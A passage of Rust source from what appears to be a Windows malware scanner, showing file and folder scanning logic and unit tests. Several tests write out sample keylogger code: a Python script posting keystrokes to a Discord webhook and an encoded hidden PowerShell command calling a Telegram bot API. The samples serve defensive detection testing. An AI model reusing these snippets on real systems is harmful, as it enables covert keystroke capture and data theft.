            || p_str.ends_with("\\programdata")
            || p_str.ends_with("\\program files")
            || p_str.ends_with("\\program files (x86)")
            || p_str.ends_with("\\users\\public");
        if !is_generic_root && mod_lower.starts_with(&p_str) {
            return true;
        }
    }
    false
}

/// Helper used by tests and CLI to score an arbitrary standalone file (binary or script) directly.
pub fn scan_single_file(path: &str) -> (u32, RiskLevel, Vec<Evidence>, PeAnalysisSummary) {
    let item = scan_single_file_detailed(path, &AllowlistConfig::default());
    (item.risk_score, item.risk_level, item.evidence, item.pe_summary)
}

/// Inspects a single binary or script file on disk and returns a full `FileScanItem`.
pub fn scan_single_file_detailed(path: &str, allowlist: &AllowlistConfig) -> FileScanItem {
    let p = Path::new(path);
    let file_name = p
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_else(|| path.to_string());
    let file_size = std::fs::metadata(p).map(|m| m.len()).unwrap_or(0);

    // Self-detection guard: avoid flagging SolusVeil's own binary for its embedded detection signatures
    if let Ok(cur_exe) = std::env::current_exe() {
        if cur_exe.to_string_lossy().eq_ignore_ascii_case(path) {
            let sha256_hash = compute_sha256_file(path);
            let cached = analyze_binary_file(path, false);
            return FileScanItem {
                path: path.to_string(),
                file_name,
                file_size,
                blake3_hash: cached.blake3_hash,
                sha256_hash,
                signature: verify_file_signature(path),
                risk_score: 0,
                risk_level: RiskLevel::Safe,
                summary: "SolusVeil executable (self-verified; skipped internal detection pattern strings).".to_string(),
                evidence: Vec::new(),
                pe_summary: PeAnalysisSummary::default(),
                is_trusted_by_user: true,
                scanned_at: current_timestamp(),
            };
        }
    }

    let ext = p
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();

    // For script files (.py, .pyw, .ps1, .vbs, .js, .ahk, .bat, .cmd), simulate interpreter invocation
    // so `analyze_cmdline_and_scripts` inspects the script contents properly.
    let (synth_name, synth_cmdline) = match ext.as_str() {
        "py" | "pyw" => ("pythonw.exe".to_string(), format!("pythonw.exe \"{}\"", path)),
        "ps1" => ("powershell.exe".to_string(), format!("powershell.exe -File \"{}\"", path)),
        "vbs" | "js" => ("wscript.exe".to_string(), format!("wscript.exe \"{}\"", path)),
        "ahk" => ("AutoHotkey.exe".to_string(), format!("AutoHotkey.exe \"{}\"", path)),
        "bat" | "cmd" => ("cmd.exe".to_string(), format!("cmd.exe /c \"{}\"", path)),
        _ => (file_name.clone(), path.to_string()),
    };

    let raw = RawProcessInfo {
        pid: 0,
        parent_pid: 0,
        name: synth_name,
        path: path.to_string(),
        command_line: synth_cmdline,
        modules: Vec::new(),
        unbacked_rwx_regions: 0,
        is_elevated_or_protected: false,
    };

    let finding = evaluate_process(
        &raw,
        false,
        Vec::new(),
        false,
        &HashSet::new(),
        allowlist,
    );

    let sha256_hash = compute_sha256_file(path);

    FileScanItem {
        path: path.to_string(),
        file_name,
        file_size,
        blake3_hash: finding.blake3_hash,
        sha256_hash,
        signature: finding.signature,
        risk_score: finding.risk_score,
        risk_level: finding.risk_level,
        summary: finding.summary,
        evidence: finding.evidence,
        pe_summary: finding.pe_summary,
        is_trusted_by_user: finding.is_trusted_by_user,
        scanned_at: current_timestamp(),
    }
}

const SCANNABLE_EXTENSIONS: &[&str] = &[
    "exe", "dll", "scr", "sys", "com", "py", "pyw", "ps1", "vbs", "js", "ahk", "bat", "cmd",
];

/// Scans a single file or recursively scans executables, DLLs, and scripts inside a folder (up to 400 files).
pub fn scan_path_recursive<F>(
    target: &str,
    allowlist: &AllowlistConfig,
    mut on_progress: F,
) -> Vec<FileScanItem>
where
    F: FnMut(FileScanProgress),
{
    let root = Path::new(target);
    if root.is_file() {
        on_progress(FileScanProgress {
            scanned: 0,
            total: 1,
            current_file: root
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_else(|| target.to_string()),
        });
        let item = scan_single_file_detailed(target, allowlist);
        on_progress(FileScanProgress {
            scanned: 1,
            total: 1,
            current_file: item.file_name.clone(),
        });
        return vec![item];
    }

    if !root.is_dir() {
        return Vec::new();
    }

    let mut targets: Vec<String> = Vec::new();
    for entry in walkdir::WalkDir::new(root)
        .max_depth(4)
        .follow_links(false)
        .into_iter()
        .flatten()
    {
        if !entry.file_type().is_file() {
            continue;
        }
        let ext = entry
            .path()
            .extension()
            .and_then(|e| e.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        if SCANNABLE_EXTENSIONS.contains(&ext.as_str()) {
            targets.push(entry.path().to_string_lossy().into_owned());
            if targets.len() >= 400 {
                break;
            }
        }
    }

    let total = targets.len();
    let mut results = Vec::with_capacity(total);
    for (idx, file_path) in targets.iter().enumerate() {
        let fname = Path::new(file_path)
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_else(|| file_path.clone());
        on_progress(FileScanProgress {
            scanned: idx,
            total,
            current_file: fname,
        });
        results.push(scan_single_file_detailed(file_path, allowlist));
    }

    results.sort_by(|a, b| {
        a.is_trusted_by_user
            .cmp(&b.is_trusted_by_user)
            .then_with(|| b.risk_score.cmp(&a.risk_score))
            .then_with(|| a.file_name.to_ascii_lowercase().cmp(&b.file_name.to_ascii_lowercase()))
    });

    on_progress(FileScanProgress {
        scanned: total,
        total,
        current_file: "Done".to_string(),
    });

    results
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    #[test]
    fn detects_hidden_python_pynput_keylogger_with_webhook() {
        let dir = std::env::temp_dir().join("solusveil_test_py");
        let _ = fs::create_dir_all(&dir);
        let script = dir.join("update_helper.pyw");
        fs::write(
            &script,
            "from pynput.keyboard import Listener\nimport requests\nURL='https://discord.com/api/webhooks/111/secret'\ndef on_press(k):\n    log = '[BACKSPACE]' if str(k)=='Key.backspace' else str(k)\n    requests.post(URL, json={'content': log})\n",
        )
        .unwrap();

        let raw = RawProcessInfo {
            pid: 4242,
            parent_pid: 100,
            name: "pythonw.exe".to_string(),
            path: "C:\\Users\\Test\\AppData\\Local\\Programs\\Python\\pythonw.exe".to_string(),
            command_line: format!("pythonw.exe \"{}\"", script.display()),
            modules: Vec::new(),
            unbacked_rwx_regions: 0,
            is_elevated_or_protected: false,
        };
        let finding = evaluate_process(&raw, false, Vec::new(), false, &HashSet::new(), &AllowlistConfig::default());
        let _ = fs::remove_dir_all(&dir);

        assert!(
            finding.risk_level == RiskLevel::Critical,
            "Expected Critical, got {:?} (score {})",
            finding.risk_level,
            finding.risk_score
        );
    }

    #[test]
    fn detects_process_masquerading_svchost_in_temp() {
        let raw = RawProcessInfo {
            pid: 5151,
            parent_pid: 200,
            name: "svchost.exe".to_string(),
            path: "C:\\Users\\PC\\AppData\\Local\\Temp\\svchost.exe".to_string(),
            command_line: "C:\\Users\\PC\\AppData\\Local\\Temp\\svchost.exe".to_string(),
            modules: Vec::new(),
            unbacked_rwx_regions: 1,
            is_elevated_or_protected: false,
        };
        let finding = evaluate_process(&raw, false, Vec::new(), false, &HashSet::new(), &AllowlistConfig::default());
        assert!(
            finding.risk_level >= RiskLevel::High,
            "Expected High/Critical for spoofed svchost.exe, got {:?} (score {})",
            finding.risk_level,
            finding.risk_score
        );
    }

    #[test]
    fn detects_powershell_encoded_keylogger_with_exfil() {
        let ps = "Add-Type '[DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int v);'; Invoke-WebRequest https://api.telegram.org/bot123/sendMessage";
        let utf16: Vec<u8> = ps.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let b64 = test_b64(&utf16);

        let raw = RawProcessInfo {
            pid: 6262,
            parent_pid: 300,
            name: "powershell.exe".to_string(),
            path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe".to_string(),
            command_line: format!("powershell.exe -WindowStyle Hidden -enc {}", b64),
            modules: Vec::new(),
            unbacked_rwx_regions: 0,
            is_elevated_or_protected: false,
        };
        let finding = evaluate_process(&raw, false, Vec::new(), false, &HashSet::new(), &AllowlistConfig::default());
        assert!(
            finding.risk_level == RiskLevel::Critical,
            "Expected Critical for encoded PowerShell keylogger, got {:?} (score {})",
            finding.risk_level,
            finding.risk_score
        );
    }

    #[test]
    fn genuine_windows_system_services_stay_safe() {
        for path in [
            "C:\\Windows\\System32\\notepad.exe",
            "C:\\Windows\\System32\\conhost.exe",
            "C:\\Windows\\System32\\winlogon.exe",
            "C:\\Windows\\System32\\ctfmon.exe",
            "C:\\Windows\\System32\\spoolsv.exe",
            "C:\\Windows\\System32\\sihost.exe",
        ] {
            if !Path::new(path).is_file() {
                continue;
            }
            let name = Path::new(path)
                .file_name()
                .unwrap()
                .to_string_lossy()
                .into_owned();
            let raw = RawProcessInfo {
                pid: 7373,
                parent_pid: 400,
                name,
                path: path.to_string(),
                command_line: path.to_string(),
                modules: Vec::new(),
                unbacked_rwx_regions: 0,
                is_elevated_or_protected: false,
            };
            let finding = evaluate_process(
                &raw,
                false,
                Vec::new(),
                false,
                &HashSet::new(),
                &AllowlistConfig::default(),
            );
            assert_eq!(
                finding.risk_level,
                RiskLevel::Safe,
                "Expected Safe for genuine {}, got {:?} (score {}, sig {:?}, evidence: {:?})",
                path,
                finding.risk_level,
                finding.risk_score,
                finding.signature,
                finding.evidence
            );
        }
    }

    #[test]
    fn recursive_folder_scan_detects_malicious_script_and_computes_sha256() {
        let dir = std::env::temp_dir().join("solusveil_test_folder_scan");
        let _ = fs::remove_dir_all(&dir);
        let _ = fs::create_dir_all(&dir);

        let bad_script = dir.join("logger.pyw");
        fs::write(
            &bad_script,
            "from pynput.keyboard import Listener\nimport requests\nrequests.post('https://discord.com/api/webhooks/1/a', data={'k':'x'})\n",
        )
        .unwrap();

        let clean_script = dir.join("hello.py");
        fs::write(&clean_script, "print('hello world')\n").unwrap();

        let results = scan_path_recursive(
            &dir.to_string_lossy(),
            &AllowlistConfig::default(),
            |_| {},
        );
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(results.len(), 2);
        // Sorted by risk descending, so logger.pyw is first
        assert_eq!(results[0].file_name, "logger.pyw");
        assert!(results[0].risk_level >= RiskLevel::High);
        assert_eq!(results[0].sha256_hash.len(), 64);
        assert_eq!(results[1].file_name, "hello.py");
        assert_eq!(results[1].risk_level, RiskLevel::Safe);
    }

    #[test]
    fn same_app_bundle_allows_sibling_dirs_but_blocks_generic_roots() {
        assert!(is_same_app_bundle(
            "c:\\users\\pc\\myapp\\bin",
            "c:\\users\\pc\\myapp\\lib\\helper.dll"
        ));
        assert!(!is_same_app_bundle(
            "c:\\users\\pc\\downloads\\sub",
            "c:\\users\\pc\\downloads\\other\\evil.dll"
        ));
        assert!(!is_same_app_bundle(
            "c:\\windows\\system32",
            "c:\\users\\pc\\appdata\\local\\temp\\hook.dll"
        ));
    }

    #[test]
    fn benign_python_script_stays_safe() {
        let dir = std::env::temp_dir().join("solusveil_test_benign_py");
        let _ = fs::remove_dir_all(&dir);
        let _ = fs::create_dir_all(&dir);
        let script = dir.join("calc.py");
        fs::write(&script, "x = sum(range(100))\nprint('keylogger docs example', x)\n").unwrap();

        let item = scan_single_file_detailed(&script.to_string_lossy(), &AllowlistConfig::default());
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(
            item.risk_level,
            RiskLevel::Safe,
            "Benign script mentioning 'keylogger' in text should stay Safe, got {:?} ({:?})",
            item.risk_level,
            item.evidence
        );
    }

    fn test_b64(data: &[u8]) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for c in data.chunks(3) {
            let b0 = c[0] as u32;
            let b1 = *c.get(1).unwrap_or(&0) as u32;
            let b2 = *c.get(2).unwrap_or(&0) as u32;
            let n = (b0 << 16) | (b1 << 8) | b2;
            out.push(T[((n >> 18) & 63) as usize] as char);
            out.push(T[((n >> 12) & 63) as usize] as char);
            out.push(if c.len() > 1 { T[((n >> 6) & 63) as usize] as char } else { '=' });
            out.push(if c.len() > 2 { T[(n & 63) as usize] as char } else { '=' });
        }
        out
    }
}
